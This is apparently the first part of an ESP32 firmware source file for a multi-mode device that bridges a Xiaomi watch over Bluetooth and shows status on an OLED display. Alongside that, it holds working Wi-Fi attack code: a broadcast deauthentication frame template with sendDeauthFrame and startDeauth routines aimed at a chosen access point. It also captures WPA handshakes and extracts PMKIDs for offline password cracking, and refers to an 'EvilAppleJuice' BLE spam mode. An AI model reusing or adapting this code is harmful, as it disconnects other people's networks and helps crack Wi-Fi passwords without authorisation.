// Suppress warnings that ESP-IDF's stricter defaults turn into build errors
#pragma GCC diagnostic ignored "-Wunused-function"
#pragma GCC diagnostic ignored "-Wunused-variable"
#pragma GCC diagnostic ignored "-Wunused-but-set-variable"
#pragma GCC diagnostic ignored "-Wmaybe-uninitialized"

#include <Arduino.h>
#include <cstdarg>
#include <climits>
#include <map>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_bt.h>
#include <esp_bt_main.h>
#include <string>
#include <WebServer.h>
#include <HTTPClient.h>
#include <WiFiClientSecure.h>
#include <ESPmDNS.h>
#include <Preferences.h>
#include <SPIFFS.h>
#include <ArduinoJson.h>
#include <opus.h>
#include <U8g2lib.h>
#include <Wire.h>
#include <BluetoothSerial.h>
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEServer.h>
#include <BLEAdvertising.h>
#include "devices.hpp"
#include <freertos/FreeRTOS.h>
#include <freertos/queue.h>
#include <freertos/semphr.h>
#include <freertos/task.h>
#include <mbedtls/aes.h>
#include <mbedtls/base64.h>
#include <mbedtls/ccm.h>
#include <mbedtls/md.h>
#include <mbedtls/platform_util.h>
#include <esp_heap_caps.h>
#include <esp_system.h>
#include <esp_spi_flash.h>
#include <esp_partition.h>
#include <esp_ota_ops.h>
#include <Update.h>
#ifndef HOSHINO_DISABLE_LWIP_OVERRIDE
#include <lwip_napt_override.h>
#endif
extern "C" {
#include <lwip/ip4_addr.h>
#include <lwip/lwip_napt.h>
#include <lwip/netif.h>
#include <lwip/pbuf.h>
#include <lwip/tcpip.h>
#include <lwip/dns.h>
}

// 前向声明：项目3函数（定义在文件后面，但在namespace{}外部）
String scanWifiP3();
void startCapture(const String& targetSsid, const uint8_t* targetBssid, int channel, const String& password);
void stopCapture();
void wifiEventHandler(WiFiEvent_t event);
extern const char kProject3WebUi[];
extern const char kProject4WebUi[];
extern const char kProject5WebUi[];
extern const char kOtaWebUi[];

namespace {
constexpr uint16_t kPort = 80;
constexpr size_t kMaxBody = 16 * 1024;
constexpr uint32_t kHttpTimeoutMs = 25000;
constexpr uint32_t kWatchScanSeconds = 8;
constexpr uint32_t kWatchVersionResponseTimeoutMs = 5000;
constexpr uint32_t kWatchBridgeResponseTimeoutMs = 12000;
constexpr uint32_t kWatchQuickAppLaunchWaitMs = 3000;
constexpr uint32_t kWatchQuickAppWakeResponseTimeoutMs = 5000;
constexpr uint32_t kWatchQuickAppWakeRetryDelayMs = 2500;
constexpr uint8_t kWatchQuickAppWakeAttempts = 3;
// Round-3/Weather captures reached the Xiaomi SPP service on RFCOMM server
// channel 5. Do not hard-code it as the only path: resolve via SDP first, then
// prefer channel 5 when advertised and only use it as a bounded fallback.
constexpr int kWatchObservedSppChannel = 5;
constexpr uint32_t kWatchSdpCacheMs = 30 * 60 * 1000;
// Engineering targets inferred from the official trace and the user's observed
// 5-10 s offline failure window. These are deliberately configurable-in-code
// guards, not claimed Xiaomi protocol constants.
constexpr uint32_t kXiaoAiRollingFirstAudioMs = 1200;
constexpr uint32_t kXiaoAiRollingIntervalMs = 1600;
constexpr uint32_t kXiaoAiNoProgressTimeoutMs = 7500;
constexpr uint32_t kXiaoAiEndDelayMs = 350;
constexpr uint32_t kXiaoAiContextIdleResetMs = 10 * 60 * 1000;
constexpr uint32_t kBenchAckTimeoutMs = 8000;
constexpr uint32_t kBenchControlTimeoutMs = 8000;
constexpr uint32_t kBenchControlGapMs = 150;
constexpr uint32_t kBenchPacedChunkGapMs = 25;
constexpr uint8_t kBenchChunkRetries = 2;
constexpr size_t kBenchChunkRawMax = 512;
constexpr char kHoshinoQuickAppPackage[] = "com.hoshino.app";
constexpr char kApSsid[] = "Vela-Bridge";
constexpr uint8_t kSetupWifiScanMaxResults = 20;
constexpr uint32_t kSetupBluetoothScanMs = 8000;
constexpr uint8_t kSetupBluetoothScanMaxResults = 20;
// 蓝牙 Classic SPP 本地设备名（手表侧看到的"手机"名）。
constexpr char kBtLocalName[] = "Vela-Gateway";
// BOOT is GPIO0. It is active-low after normal firmware startup; holding it
// at reset still has the ESP32 ROM download-mode meaning and is not changed.
constexpr int kSetupTriggerPin = 0;
constexpr uint32_t kSetupTriggerHoldMs = 10000;  // 10秒长按重置

// ---------- OLED 状态屏（SSD1306 128x64 I2C）----------
// SDA=21, SCL=22（BOOT 使用 GPIO0；21/22 空闲）。
// 全屏 framebuffer 仅 1024 字节，对紧张的堆影响可忽略；不开新任务，
// 直接在 loop() 里定时刷新，只读现有状态变量。
constexpr int kOledSdaPin = 21;
constexpr int kOledSclPin = 22;
constexpr uint8_t kOledI2cAddr = 0x3C;
constexpr uint32_t kDisplayRefreshMs = 250;
U8G2_SSD1306_128X64_NONAME_F_HW_I2C display(U8G2_R0, U8X8_PIN_NONE, kOledSclPin, kOledSdaPin);
bool gDisplayReady = false;
bool gDisplayInitDeferred = false;
uint32_t gLastDisplayMs = 0;

// ---------- 心跳 LED（板载 D2 = GPIO2 = LED_BUILTIN）----------
// 在 loop() 里按桥接状态以不同频率翻转，既指示主循环存活，也反映当前状态。
#if defined(LED_BUILTIN)
constexpr int kHeartbeatLedPin = LED_BUILTIN;
#else
constexpr int kHeartbeatLedPin = 2;  // uPesy WROOM: GPIO2 (丝印 D2)
#endif
bool gLedOn = false;
uint32_t gLastLedMs = 0;

// 显示函数定义在状态变量之后（见文件后部），那里 gSetupMode /
// gWatchBridgeState / 网络计数器等均已声明。
void initDisplay();
void renderDisplay();
void serviceHeartbeatLed();

constexpr uint8_t kSppV1VersionRequest[] = {
    0xba, 0xdc, 0xfe, 0x00, 0xc0, 0x03, 0x00, 0x00, 0x00, 0x00, 0xef,
};
constexpr uint8_t kSppHello[] = {
    0xba, 0xdc, 0xfe, 0x00, 0xc0, 0x03, 0x00, 0x00, 0x01, 0x00, 0xef,
};
constexpr uint32_t kSppHelloDrainWindowMs = 100;
constexpr size_t kSppHelloDrainMaxBytes = 128;
constexpr uint8_t kSppV2SessionStartRequest[] = {
    0xa5, 0xa5, 0x02, 0x00, 0x16, 0x00, 0x1d, 0x4d,
    0x01, 0x01, 0x03, 0x00, 0x01, 0x00, 0x00,
    0x02, 0x02, 0x00, 0x00, 0xfc,
    0x03, 0x02, 0x00, 0x20, 0x00,
    0x04, 0x02, 0x00, 0x10, 0x27,
};

WebServer server(kPort);
Preferences prefs;
BluetoothSerial watchBt;
struct SetupBluetoothDevice {
  char name[49]{};
  char address[18]{};
  int rssi = 0;
  uint32_t cod = 0;
};
static SetupBluetoothDevice gSetupBluetoothResults[kSetupBluetoothScanMaxResults]{};
static volatile bool gSetupBluetoothScanRunning = false;
static volatile bool gSetupBluetoothScanReady = false;
static volatile bool gSetupBluetoothScanFailed = false;
static volatile uint8_t gSetupBluetoothResultCount = 0;
constexpr size_t kWatchRxQueueBytes = 4 * 1024;
QueueHandle_t watchRxQueue = nullptr;
volatile uint32_t watchRxDroppedBytes = 0;
static size_t gSppRxBuffered = 0;
static uint32_t gSppRxResyncBytes = 0;
static uint32_t gSppRxCrcFailures = 0;
static uint32_t gSppRxOversizeHeaders = 0;
static uint32_t gSppRxPartialTimeouts = 0;
static uint32_t gBenchInterChunkGapMs = 0;
static bool gSppTxCoalesced = true;
static int gWatchResolvedSppChannel = 0;
static uint32_t gWatchSdpResolvedMs = 0;
static char gWatchSdpSource[24] = "unresolved";
static char gWatchSdpAddress[18]{};
String ssid, wifiPass, baseUrl, apiKey, model, asrModel, asrLanguage, localToken, caPem, apPassword, watchMac, watchAuthKey;
bool allowInsecureTls = false;
bool serialAudioExport = false;
bool nativeXiaoAiReturn = true;
bool autoConnectWatch = false;
bool autoFactoryResetEnabled = false; // 10分钟无连接自动恢复出厂（默认关闭）
bool chatAfterAsr = true;
bool captureChannel8 = false;
volatile bool gXiaoAiEndPending = false;
volatile uint32_t gXiaoAiEndDueMs = 0;
volatile uint32_t gXiaoAiSessionSerial = 0;
volatile uint32_t gXiaoAiActiveSessionId = 0;
volatile bool gXiaoAiSessionActive = false;
volatile bool gXiaoAiFinalSent = false;
volatile uint32_t gXiaoAiSessionStartedMs = 0;
volatile uint32_t gXiaoAiLastProgressMs = 0;
volatile uint32_t gXiaoAiAudioMs = 0;
volatile uint32_t gXiaoAiNextPartialAudioMs = kXiaoAiRollingFirstAudioMs;
volatile bool gXiaoAiFinalAsrPending = false;
volatile uint32_t gXiaoAiFinalPendingSessionId = 0;
volatile bool gXiaoAiAwaitAssistant = false;
volatile uint32_t gXiaoAiAssistantDoneSessionId = 0;
volatile uint32_t gXiaoAiPartialSentCount = 0;
bool gWatchAutoReconnectSuppressed = false;
uint32_t gNextWatchAutoConnectMs = 0;

// ---- 项目切换 ----
// project mode in NVS: 1 = Project 1 (watch gateway), 2 = Project 2 (EvilAppleJuice BLE), 3 = Project 3 (WiFi capture)
static int gProjectMode = 1;
// 兼容旧版布尔标志
static bool gProject2Mode = false;
static bool gProject3Mode = false;
static bool gProject4Mode = false;
static bool gProject5Mode = false;   // 项目5：网络测速
static bool gOtaMode = false;        // 空中升级模式
static volatile bool gSpeedTestStop = false;  // 测速停止标志
// 测速实时状态（后台任务更新，HTTP轮询读取）
static volatile bool gSpeedTestRunning = false;
static volatile bool gSpeedTestCompleted = false;
static volatile bool gSpeedTestDownloadMode = true;  // true=下行, false=上行
static volatile unsigned long gSpeedTestTotalBytes = 0;
static volatile unsigned long gSpeedTestStartMs = 0;
static volatile unsigned long gSpeedTestDurationMs = 0;
static volatile double gSpeedTestCurrentKbps = 0;
static volatile double gSpeedTestMaxKbps = 0;
static volatile bool gSpeedTestStopped = false;
static String gSpeedTestHost = "";
static volatile unsigned long gSpeedTestLastUpdateMs = 0;
static volatile unsigned long gSpeedTestLastIntervalBytes = 0;
// OTA上传状态
static size_t s_otaTotalWritten = 0;
static uint32_t s_otaFlashAddr = 0;
static uint32_t s_otaWriteAddr = 0;
static String s_otaFileName = "";
static String s_otaError = "";
static uint32_t s_otaLastErasedSector = 0xFFFFFFFF;
static bool s_otaIsFirmware = false;  // true=使用Update库(支持回滚), false=原始SPI写入
static bool gProject2BleReady = false;

// EvilAppleJuice BLE广播全局变量
BLEAdvertising *pAdvertising = nullptr;

// ---- 项目3：WiFi握手包抓取 ----
// PCAP文件格式结构
#pragma pack(push, 1)
struct PcapGlobalHeader {
  uint32_t magic_number = 0xA1B2C3D4;
  uint16_t version_major = 2;
  uint16_t version_minor = 4;
  int32_t  thiszone = 0;
  uint32_t sigfigs = 0;
  uint32_t snaplen = 65535;
  uint32_t network = 105; // LINKTYPE_IEEE802_11_RADIOTAP
};
struct PcapRecordHeader {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
};
#pragma pack(pop)

// 项目3状态
#define PCAP_MAX_SIZE (100 * 1024)  // 100KB最大PCAP
static uint8_t *gPcapBuffer = nullptr;
static size_t gPcapSize = 0;
static bool gCaptureRunning = false;
static bool gCaptureFinished = false;
static int gCaptureChannel = 1;
static String gTargetSsid;
static uint8_t gTargetBssid[6] = {0};
static uint32_t gCaptureStartMs = 0;
static uint32_t gCaptureTimeoutSec = 30;
static uint32_t gCaptureFrameCount = 0;
static bool gWifiScanInProgress = false;
static bool gWifiConnected = false;
static bool gConnectInProgress = false;
static String gConnectedSsid;
static String gConnectError;
static unsigned long gConnectStartMs = 0;

// ---- 项目4：小米手环上网桥接 (Mi Band Fetch) ----
static String gP4BtAddr;           // 已连接手环蓝牙地址
static String gP4BtName;           // 已连接手环名称
static String gP4BtKey;            // 手环密钥（类似项目1的AuthKey）
static bool gP4WifiConnected = false;
static bool gP4WifiConnecting = false;
static String gP4WifiSsid;
static String gP4WifiError;
static bool gP4BtConnected = false;
static bool gP4BtConnecting = false;
static bool gP4BtScanRunning = false;
static bool gP4BtScanReady = false;
static bool gP4BtScanFailed = false;
static SetupBluetoothDevice gP4BtResults[kSetupBluetoothScanMaxResults]{};
static volatile uint8_t gP4BtResultCount = 0;
static bool gP4ProxyRunning = false;
static String gP4ActivePackage;    // 当前快应用包名
static String gP4SppRxBuffer;      // SPP接收缓冲区
static uint32_t gP4FetchCount = 0;
static uint32_t gP4FetchErrors = 0;
static uint32_t gP4HsCount = 0;     // 握手计数
static bool gP4HsDone = false;     // 握手完成
static String gP4PeerPackage;      // 对端声明的包名
static String gP4LastFetchUrl;     // 最后一次请求的URL
static int gP4LastFetchStatus = 0; // 最后一次请求状态码
static unsigned long gP4LastActivityMs = 0;
// 项目4 使用 Classic BT SPP（和项目一相同），不用 BLE
static bool gP4SppConnected = false;     // SPP 连接是否成功
static int gP4BtReconnectAttempts = 0;   // BT 重连尝试次数
static unsigned long gP4WifiConnectStartMs = 0; // WiFi连接开始时间

// 项目4 WiFi 事件处理器 — 和项目一一样依赖 WiFi.setAutoReconnect(true)
// 事件只用于更新 UI 状态，不主动断开连接（ESP32 会自动重连）
void p4WifiEventHandler(WiFiEvent_t event) {
  switch (event) {
    case ARDUINO_EVENT_WIFI_STA_CONNECTED:
      Serial.println("P4_WIFI_EVENT_STA_CONNECTED");
      break;
    case ARDUINO_EVENT_WIFI_STA_GOT_IP:
      gP4WifiConnected = true;
      gP4WifiConnecting = false;
      gP4WifiError = "";
      gP4WifiConnectStartMs = 0;
      Serial.printf("P4_WIFI_EVENT_GOT_IP ip=%s\n", WiFi.localIP().toString().c_str());
      break;
    case ARDUINO_EVENT_WIFI_STA_DISCONNECTED:
      // 不主动标记失败 — 让 setAutoReconnect 处理重连
      // p4Loop 的超时兜底会在 30 秒后判定失败
      if (gP4WifiConnected) {
        gP4WifiConnected = false;
        Serial.println("P4_WIFI_EVENT_DISCONNECTED (auto-reconnect in progress)");
      }
      break;
    default:
      break;
  }
}

// ---- 项目3实时日志缓冲区 ----
#define CAPTURE_LOG_MAX 40
static String gCaptureLog[CAPTURE_LOG_MAX];
static int gCaptureLogCount = 0;
static int gCaptureLogHead = 0;  // 环形缓冲区头指针

void captureLog(const char* fmt, ...) {
  char buf[256];
  va_list args;
  va_start(args, fmt);
  vsnprintf(buf, sizeof(buf), fmt, args);
  va_end(args);
  
  // 格式: [秒.毫秒] 消息
  uint32_t now = millis();
  char ts[32];
  snprintf(ts, sizeof(ts), "[%lu.%03lu] ", (unsigned long)(now / 1000), (unsigned long)(now % 1000));
  
  int idx = (gCaptureLogHead + gCaptureLogCount) % CAPTURE_LOG_MAX;
  gCaptureLog[idx] = String(ts) + buf;
  if (gCaptureLogCount < CAPTURE_LOG_MAX) {
    gCaptureLogCount++;
  } else {
    gCaptureLogHead = (gCaptureLogHead + 1) % CAPTURE_LOG_MAX;
  }
  Serial.printf("CAPTURE_LOG: %s%s\n", ts, buf);
}

void clearCaptureLog() {
  gCaptureLogCount = 0;
  gCaptureLogHead = 0;
  for (int i = 0; i < CAPTURE_LOG_MAX; i++) gCaptureLog[i] = "";
}

// ---- 项目3数据包环形缓冲区（Wireshark风格）----
#define PACKET_LOG_MAX 60
struct PacketEntry {
  uint32_t timestamp;     // 相对时间戳(ms)
  uint8_t frameType;      // 0=管理 1=控制 2=数据
  uint8_t subtype;        // 子类型
  uint8_t srcMac[6];      // 源MAC
  uint8_t dstMac[6];      // 目标MAC
  uint8_t bssidMac[6];    // BSSID
  int8_t rssi;            // 信号强度
  uint8_t channel;        // 信道
  uint16_t length;        // 帧长度
  char protocol[24];      // 协议名称(如"EAPOL","Auth","AssocReq","Data","Beacon","ProbeReq"等)
  char info[96];          // 详细信息
};
static PacketEntry gPacketLog[PACKET_LOG_MAX];
static int gPacketLogCount = 0;
static int gPacketLogHead = 0;
static uint32_t gPacketTotalCount = 0; // 总帧数（含被丢弃的）

void packetLogAdd(const PacketEntry& entry) {
  int idx = (gPacketLogHead + gPacketLogCount) % PACKET_LOG_MAX;
  gPacketLog[idx] = entry;
  if (gPacketLogCount < PACKET_LOG_MAX) {
    gPacketLogCount++;
  } else {
    gPacketLogHead = (gPacketLogHead + 1) % PACKET_LOG_MAX;
  }
  gPacketTotalCount++;
}

void clearPacketLog() {
  gPacketLogCount = 0;
  gPacketLogHead = 0;
  gPacketTotalCount = 0;
  memset(gPacketLog, 0, sizeof(gPacketLog));
}

// 前向声明
String macToStr(const uint8_t* mac);

// ---- Deauth帧发送 ----
// Deauth帧模板（广播目标地址，原因码2: Previous authentication no longer valid）
static const uint8_t kDeauthFrameTemplate[] = {
  0xc0, 0x00, 0x3a, 0x01,    // Frame Control: Deauth, Duration 314
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // Destination: Broadcast
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Source AP BSSID (填充)
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID (填充)
  0xf0, 0xff, 0x02, 0x00     // Fragment + Reason Code 2
};

static bool gDeauthRunning = false;
static unsigned long gDeauthLastSendMs = 0;
static uint32_t gDeauthSentCount = 0;
static uint8_t gDeauthBssid[6];
static int gDeauthChannel = 0;

// 发送Deauth帧
void sendDeauthFrame(const uint8_t* bssid, int channel) {
  uint8_t frame[sizeof(kDeauthFrameTemplate)];
  memcpy(frame, kDeauthFrameTemplate, sizeof(frame));
  memcpy(frame + 10, bssid, 6);  // Source address
  memcpy(frame + 16, bssid, 6);  // BSSID
  
  // 确保在目标信道上
  esp_wifi_set_channel((uint8_t)channel, WIFI_SECOND_CHAN_NONE);
  delay(1);
  
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
  if (err == ESP_OK) {
    gDeauthSentCount++;
    captureLog("Deauth帧已发送 → %s (ch%d)", macToStr(bssid).c_str(), channel);
  } else {
    captureLog("Deauth发送失败 err=%d", err);
  }
}

// 开始周期性Deauth攻击
void startDeauth(const uint8_t* bssid, int channel) {
  memcpy(gDeauthBssid, bssid, 6);
  gDeauthChannel = channel;
  gDeauthRunning = true;
  gDeauthSentCount = 0;
  gDeauthLastSendMs = millis();
  captureLog("启动Deauth攻击 → %s (ch%d)", macToStr(bssid).c_str(), channel);
}

// 停止Deauth攻击
void stopDeauth() {
  if (gDeauthRunning) {
    gDeauthRunning = false;
    captureLog("停止Deauth攻击，共发送 %d 帧", gDeauthSentCount);
  }
}

// ---- PMKID检测 ----
static bool gPmkidFound = false;
static uint8_t gPmkidData[16];
static uint8_t gPmkidStaMac[6];
static uint8_t gPmkidApMac[6];

// 从EAPOL帧中提取PMKID
// PMKID位于EAPOL-Key帧的Key Data字段，前16字节如果是PMKID则0x00 0x0f 0xac开头
bool extractPmkidFromEapol(uint8_t* frame, size_t len, uint8_t frameType, uint8_t subtype) {
  if (frameType != 2) return false;  // 必须是数据帧
  
  uint8_t macHdrLen = 24;
  if (subtype & 0x08) macHdrLen = 26;
  
  if (len < macHdrLen + 8 + 99) return false;
  
  uint8_t* llc = frame + macHdrLen;
  if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03) return false;
  
  uint16_t etherType = (llc[6] << 8) | llc[7];
  if (etherType != 0x888E) return false;
  
  uint8_t* eapol = llc + 8;
  // EAPOL-Key帧: Version(1) + Type(1) + Length(2) + Descriptor Type(1) + ...
  if (eapol[0] < 1 || eapol[0] > 3) return false;  // EAPOL version
  if (eapol[1] != 3) return false;  // Key frame type
  
  // Key Information字段 (2字节, 偏移3)
  uint16_t keyInfo = eapol[3] | (eapol[4] << 8);
  uint8_t keyDesc = eapol[2];  // Descriptor Type (1=RC4, 2=AES)
  
  // 检查是否是M1(AP→STA, 第1个消息): keyInfo bit 0-1 应该是 01 (请求)
  // PMKID存在于M1中，当启用PMKID时在Key Data中
  if ((keyInfo & 0x07) != 1) return false;  // 不是M1
  
  // Key Data字段从偏移99开始:
  // - Key Data Length (2 bytes, offset 97)
  // - Key Data starts at offset 99
  uint16_t keyDataLen = eapol[97] | (eapol[98] << 8);
  if (keyDataLen < 18 || len < macHdrLen + 8 + 99 + keyDataLen) return false;
  
  uint8_t* keyData = eapol + 99;
  
  // PMKID KDE格式: 0x00 0x0f 0xac + PMKID (16 bytes) + 可选OUI Type
  // 检查前3字节是否是 PMKID OUI (00-0f-ac) + Type (4 = PMKID)
  if (keyData[0] == 0x00 && keyData[1] == 0x0f && keyData[2] == 0xac && keyData[3] == 4) {
    // PMKID found! 格式: OUI(3) + Type(1) + Length(2) + PMKID(16)
    if (keyDataLen >= 22) {
      memcpy(gPmkidData, keyData + 6, 16);
      // Source MAC = AP BSSID (从24字节头中取)
      memcpy(gPmkidApMac, frame + 10, 6);
      memcpy(gPmkidStaMac, frame + 4, 6);
      gPmkidFound = true;
      captureLog("PMKID已捕获! AP=%s STA=%s", 
                 macToStr(gPmkidApMac).c_str(), macToStr(gPmkidStaMac).c_str());
      return true;
    }
  }
  return false;
}

// MAC地址格式化
String macToStr(const uint8_t* mac) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return String(buf);
}

// 解析802.11帧并填充PacketEntry
void parseWifiFrame(uint8_t* payload, size_t len, int8_t rssi, uint8_t channel, PacketEntry& pkt) {
  if (len < 24) return;
  
  uint8_t frameCtrl0 = payload[0];
  uint8_t frameCtrl1 = payload[1];
  uint8_t frameType = (frameCtrl0 >> 2) & 0x03;
  uint8_t subtype = (frameCtrl0 >> 4) & 0x0F;
  uint8_t dsFlags = frameCtrl1 & 0x03;
  
  pkt.frameType = frameType;
  pkt.subtype = subtype;
  pkt.rssi = rssi;
  pkt.channel = channel;
  pkt.length = (uint16_t)len;
  pkt.timestamp = millis();
  
  // 根据DS标志确定地址角色
  // ToDS/FromDS: 00=管理帧(Addr1=DA, Addr2=SA, Addr3=BSSID)
  //              01=ToDS(Addr1=BSSID, Addr2=SA, Addr3=DA)
  //              10=FromDS(Addr1=DA, Addr2=BSSID, Addr3=SA)
  //              11=WDS(Addr1=RA, Addr2=TA, Addr3=DA, Addr4=SA)
  if (dsFlags == 0x00) {
    memcpy(pkt.dstMac, payload + 4, 6);   // Addr1 = DA
    memcpy(pkt.srcMac, payload + 10, 6);  // Addr2 = SA
    memcpy(pkt.bssidMac, payload + 16, 6);// Addr3 = BSSID
  } else if (dsFlags == 0x01) { // ToDS
    memcpy(pkt.bssidMac, payload + 4, 6); // Addr1 = BSSID
    memcpy(pkt.srcMac, payload + 10, 6);  // Addr2 = SA
    memcpy(pkt.dstMac, payload + 16, 6); // Addr3 = DA
  } else if (dsFlags == 0x02) { // FromDS
    memcpy(pkt.dstMac, payload + 4, 6);   // Addr1 = DA
    memcpy(pkt.bssidMac, payload + 10, 6);// Addr2 = BSSID
    memcpy(pkt.srcMac, payload + 16, 6); // Addr3 = SA
  } else {
    memcpy(pkt.dstMac, payload + 4, 6);
    memcpy(pkt.srcMac, payload + 10, 6);
    memcpy(pkt.bssidMac, payload + 16, 6);
  }
  
  // 协议名称和信息
  if (frameType == 0) { // 管理帧
    static const char* mgmtNames[] = {
      "AssocReq", "AssocResp", "ReassocReq", "ReassocResp",
      "ProbeReq", "ProbeResp", "TimingAdv", "Reserved",
      "Beacon", "ATIM", "Disassoc", "Auth",
      "Deauth", "Action", "ActionNoAck", "Reserved"
    };
    strncpy(pkt.protocol, mgmtNames[subtype < 16 ? subtype : 15], sizeof(pkt.protocol)-1);
    
    if (subtype == 8) { // Beacon
      snprintf(pkt.info, sizeof(pkt.info), "Beacon frame, len=%d", (int)len);
    } else if (subtype == 5) { // ProbeReq
      snprintf(pkt.info, sizeof(pkt.info), "Probe Request, len=%d", (int)len);
    } else if (subtype == 4) { // ProbeResp
      snprintf(pkt.info, sizeof(pkt.info), "Probe Response, len=%d", (int)len);
    } else if (subtype == 11) { // Auth
      if (len >= 30) {
        uint16_t authAlg = payload[24] | (payload[25] << 8);
        uint16_t authSeq = payload[26] | (payload[27] << 8);
        uint16_t authStatus = payload[28] | (payload[29] << 8);
        snprintf(pkt.info, sizeof(pkt.info), "Auth alg=%d seq=%d status=%d", authAlg, authSeq, authStatus);
      } else {
        snprintf(pkt.info, sizeof(pkt.info), "Authentication frame");
      }
    } else if (subtype == 0) { // AssocReq
      snprintf(pkt.info, sizeof(pkt.info), "Association Request, len=%d", (int)len);
    } else if (subtype == 1) { // AssocResp
      if (len >= 30) {
        uint16_t capab = payload[24] | (payload[25] << 8);
        uint16_t status = payload[26] | (payload[27] << 8);
        uint16_t aid = payload[28] | (payload[29] << 8);
        snprintf(pkt.info, sizeof(pkt.info), "AssocResp status=%d AID=%d", status, aid);
      }
    } else if (subtype == 10) { // Deauth
      if (len >= 26) {
        uint16_t reason = payload[24] | (payload[25] << 8);
        snprintf(pkt.info, sizeof(pkt.info), "Deauth reason=%d", reason);
      }
    } else if (subtype == 12) { // Deauth (old)
      snprintf(pkt.info, sizeof(pkt.info), "Deauthentication frame");
    } else {
      snprintf(pkt.info, sizeof(pkt.info), "%s, len=%d", pkt.protocol, (int)len);
    }
  } else if (frameType == 1) { // 控制帧
    static const char* ctrlNames[] = {
      "Reserved","Reserved","Reserved","Reserved",
      "BeamRpt","VHTNP","Reserved","Reserved",
      "BlockAckReq","BlockAck","PS-Poll","RTS",
      "CTS","ACK","CF-End","CF-EndAck"
    };
    strncpy(pkt.protocol, ctrlNames[subtype < 16 ? subtype : 15], sizeof(pkt.protocol)-1);
    snprintf(pkt.info, sizeof(pkt.info), "%s, len=%d", pkt.protocol, (int)len);
  } else if (frameType == 2) { // 数据帧
    // 检查是否QoS
    uint8_t macHdrLen = 24;
    if (subtype & 0x08) macHdrLen = 26; // QoS Data
    
    // 默认协议名
    strncpy(pkt.protocol, "Data", sizeof(pkt.protocol)-1);
    
    if (len >= macHdrLen + 8) {
      uint8_t* llc = payload + macHdrLen;
      if (llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03) {
        uint16_t etherType = (llc[6] << 8) | llc[7];
        if (etherType == 0x888E) {
          strncpy(pkt.protocol, "EAPOL", sizeof(pkt.protocol)-1);
          // 解析EAPOL Key信息
          if (len >= macHdrLen + 8 + 99) {
            uint8_t* eapol = llc + 8;
            uint8_t keyType = eapol[1]; // Key Info
            uint8_t keyMsg = keyType & 0x07; // bits 0-2: Key Message Number (M1-M4)
            snprintf(pkt.info, sizeof(pkt.info), "EAPOL-Key M%d len=%d %s", 
                     keyMsg, (int)len,
                     (keyMsg == 1) ? "AP→Client" :
                     (keyMsg == 2) ? "Client→AP" :
                     (keyMsg == 3) ? "AP→Client(encrypted)" :
                     (keyMsg == 4) ? "Client→AP(encrypted)" : "?");
          } else {
            snprintf(pkt.info, sizeof(pkt.info), "EAPOL Key frame, len=%d", (int)len);
          }
        } else if (etherType == 0x0800) {
          strncpy(pkt.protocol, "IPv4", sizeof(pkt.protocol)-1);
          snprintf(pkt.info, sizeof(pkt.info), "IPv4 data, len=%d", (int)len);
        } else if (etherType == 0x0806) {
          strncpy(pkt.protocol, "ARP", sizeof(pkt.protocol)-1);
          snprintf(pkt.info, sizeof(pkt.info), "ARP packet, len=%d", (int)len);
        } else if (etherType == 0x86DD) {
          strncpy(pkt.protocol, "IPv6", sizeof(pkt.protocol)-1);
          snprintf(pkt.info, sizeof(pkt.info), "IPv6 data, len=%d", (int)len);
        } else {
          snprintf(pkt.info, sizeof(pkt.info), "Data EtherType=0x%04X, len=%d", etherType, (int)len);
        }
      } else {
        snprintf(pkt.info, sizeof(pkt.info), "Data frame subtype=%d, len=%d", subtype, (int)len);
      }
    } else {
      snprintf(pkt.info, sizeof(pkt.info), "Data frame subtype=%d, len=%d", subtype, (int)len);
    }
  }
}

// ---- 网络流量监控（用于LED动态闪烁） ----
static volatile uint32_t gWatchRxBytes = 0;   // 从手表收到的字节
static volatile uint32_t gWatchTxBytes = 0;   // 发送到手表的字节
static uint32_t gTrafficSampleStartMs = 0;     // 当前采样窗口起点
static uint32_t gTrafficSampleStartBytes = 0;  // 采样窗口起点的总字节数
static uint32_t gCurrentBps = 0;               // 当前流量速率 (bytes/sec)
static uint32_t gTrafficLedCycleStartMs = 0;   // 流量LED周期起点（独立计时）
static uint32_t gTrafficLedPhaseOnMs = 0;      // 当前流量档位的亮灯时长
static uint32_t gTrafficLedPhaseOffMs = 0;     // 当前流量档位的灭灯时长
static bool gTrafficLedInOnPhase = true;       // 当前在亮灯阶段还是灭灯阶段
uint32_t gAdvDelayMs = 100;

// 重启标志：避免在HTTP handler中直接调用ESP.restart()
static volatile bool gRestartRequested = false;

// ---- 自动重连状态机 ----
static uint32_t gBootMs = 0;                     // 上电时间
static volatile uint32_t gLastWatchReconnectAttemptMs = 0; // 上次手表重连尝试/退出时间
static volatile uint32_t gWatchReconnectFailCount = 0;     // 手表连续失败次数
static uint32_t gLastWifiReconnectAttemptMs = 0;           // 上次 WiFi 重连尝试时间
static uint32_t gWifiReconnectFailCount = 0;               // WiFi 连续失败次数
static volatile bool gEverConnected = false;               // 是否曾经成功连接过
static volatile uint32_t gLastSuccessMs = 0;               // 上次成功连接时间
static volatile bool gWatchConnected = false;              // 手表桥接是否已认证连接
static bool gForceSetupPending = false;                    // setup() 跨模式保留强制配网标志
constexpr uint32_t kReconnectBackoffStepsMs[] = {3000, 5000, 10000, 30000, 60000};
constexpr size_t kReconnectBackoffCount =
    sizeof(kReconnectBackoffStepsMs) / sizeof(kReconnectBackoffStepsMs[0]);
constexpr uint32_t kFactoryResetTimeoutMs = 600000; // 10分钟无连接则恢复出厂（需手动开启）
constexpr uint32_t kReconnectStartDelayMs = 1000;   // 上电后1秒开始尝试

static uint32_t getReconnectBackoffMs(uint32_t failCount) {
  if (failCount == 0) return kReconnectBackoffStepsMs[0];
  size_t idx = failCount - 1;
  if (idx >= kReconnectBackoffCount) idx = kReconnectBackoffCount - 1;
  return kReconnectBackoffStepsMs[idx];
}
bool gMdnsStarted = false;
